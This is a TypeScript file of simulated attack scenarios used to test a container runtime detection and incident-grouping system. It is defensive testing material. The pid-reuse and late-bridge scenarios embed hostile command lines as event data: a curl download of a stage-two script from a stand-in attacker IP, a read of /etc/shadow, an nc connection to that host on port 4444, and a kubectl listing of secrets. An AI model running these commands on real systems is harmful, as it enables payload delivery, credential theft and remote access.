// The other four Phase 3 scenarios: benign-noise, two-pods, pid-reuse, late-bridge.
import { accepted, makeContainer } from '../events.js';
import { FIELDS, RULES } from '../rules.js';
import type { Scenario } from '../scenario.js';
import { killChainItems } from './killChain.js';
import { ATTACKER_IP, event, outbound, proc, type Step } from './lineage.js';

const PUBLIC_RESOLVER = '192.0.2.53'; // documentation range: looks public

// About 30 harmless events from an app's main process. The DNS lookups to a
// public resolver fire KS-RT-006 (connection to a public address, base 20),
// which stays below 25, the lowest score that may open an incident, as long as
// the pod is in an unprotected namespace and not privileged (old-cache, say).
export const benignNoise: Scenario = {
  name: 'benign-noise',
  description: 'About 30 harmless events on one pod: config reads and DNS lookups (low detections only on an unprotected pod)',
  defaultRate: 10,
  build(ctx) {
    const c = makeContainer(ctx.rng, ctx.target);
    const app = proc('node', 'node server.js', 1, 0, 'containerd-shim');
    const items = [];
    for (let i = 0; i < 30; i++) {
      const at = i * ctx.spreadMs * 2; // 30 events over about 3 minutes with the default spread
      let step: Step;
      if (i % 3 === 0) {
        step = { at, rule: RULES.dns, proc: app, fields: outbound(c, PUBLIC_RESOLVER, 53, 50_000 + i) };
      } else if (i % 3 === 1) {
        step = { at, rule: RULES.configRead, proc: app, fields: { [FIELDS.fdName]: i % 2 ? '/app/config.yaml' : '/etc/resolv.conf' } };
      } else {
        step = { at, rule: RULES.dns, proc: app };
      }
      items.push(accepted(at, event(ctx, c, step)));
    }
    return items;
  },
};

// kill-chain against two pods, interleaved in time. With two --pod flags the
// second one is used for the second pod; otherwise both are made up.
export const twoPods: Scenario = {
  name: 'two-pods',
  description: 'kill-chain on two pods, events interleaved (give --pod twice to aim at two real pods)',
  defaultRate: 10,
  build(ctx) {
    const a = makeContainer(ctx.rng, ctx.targets?.[0] ?? ctx.target);
    const b = makeContainer(ctx.rng, ctx.targets?.[1]);
    return [...killChainItems(ctx, a), ...killChainItems(ctx, b, Math.floor(ctx.spreadMs / 2))];
  },
};

// PID 4242 first runs a download, later (after a gap, same parent) a credential
// read. The tree must show two nodes for 4242: generations 0 and 1.
export const pidReuse: Scenario = {
  name: 'pid-reuse',
  description: 'PID 4242 runs curl, then later cat /etc/shadow under the same bash: two generations in the tree',
  defaultRate: 10,
  build(ctx) {
    const c = makeContainer(ctx.rng, ctx.target);
    const s = ctx.spreadMs;
    const steps: Step[] = [
      { at: 0, rule: RULES.shell, proc: proc('bash', 'bash', 214, 1, 'sh') },
      { at: s, rule: RULES.networkTool, proc: proc('curl', `curl -fsSL http://${ATTACKER_IP}/stage2.sh -o /tmp/stage2.sh`, 4242, 214, 'bash') },
      {
        at: 5 * s, rule: RULES.sensitiveRead, proc: proc('cat', 'cat /etc/shadow', 4242, 214, 'bash'),
        fields: { [FIELDS.fdName]: '/etc/shadow' },
      },
    ];
    return steps.map((st) => accepted(st.at, event(ctx, c, st)));
  },
};

// Two bursts on one pod separated by --gap (default 20 min, more than the 15 min
// quiet period), then ONE late event timestamped in the middle of the silence,
// close enough to both bursts to join them. It is sent last. --part bursts sends
// only the two bursts, --part late only the late event, so a test can look at
// the two separate incidents in between.
// For the bursts to stay separate and the late event to bridge them:
//   quiet < gap - spread <= 2 x quiet.
export const lateBridge: Scenario = {
  name: 'late-bridge',
  description: 'Two bursts more than the quiet period apart, then a late event in the gap that bridges them (--gap, --part)',
  defaultRate: 10,
  keepOrder: true,
  build(ctx) {
    const c = makeContainer(ctx.rng, ctx.target);
    const s = ctx.spreadMs;
    const g = ctx.gapMs;
    const ns = c.namespace ?? ctx.namespace;
    const steps: Step[] = [
      { at: 0, rule: RULES.shell, proc: proc('bash', 'bash', 214, 1, 'sh'), part: 'bursts' },
      { at: s, rule: RULES.networkTool, proc: proc('curl', `curl -fsSL http://${ATTACKER_IP}/stage2.sh -o /tmp/stage2.sh`, 4242, 214, 'bash'), part: 'bursts' },
      {
        at: g, rule: RULES.sensitiveRead, proc: proc('cat', 'cat /etc/shadow', 220, 214, 'bash'),
        fields: { [FIELDS.fdName]: '/etc/shadow' }, part: 'bursts',
      },
      { at: g + s, rule: RULES.outbound, proc: proc('nc', `nc ${ATTACKER_IP} 4444`, 222, 214, 'bash'), fields: outbound(c, ATTACKER_IP, 4444, 41_222), part: 'bursts' },
      // the late one: halfway through the silence between the bursts
      { at: s + Math.floor((g - s) / 2), rule: RULES.k8sApi, proc: proc('kubectl', `kubectl get secrets -n ${ns}`, 217, 214, 'bash'), part: 'late' },
    ];
    return steps.map((st) => ({ ...accepted(st.at, event(ctx, c, st)), part: st.part }));
  },
};
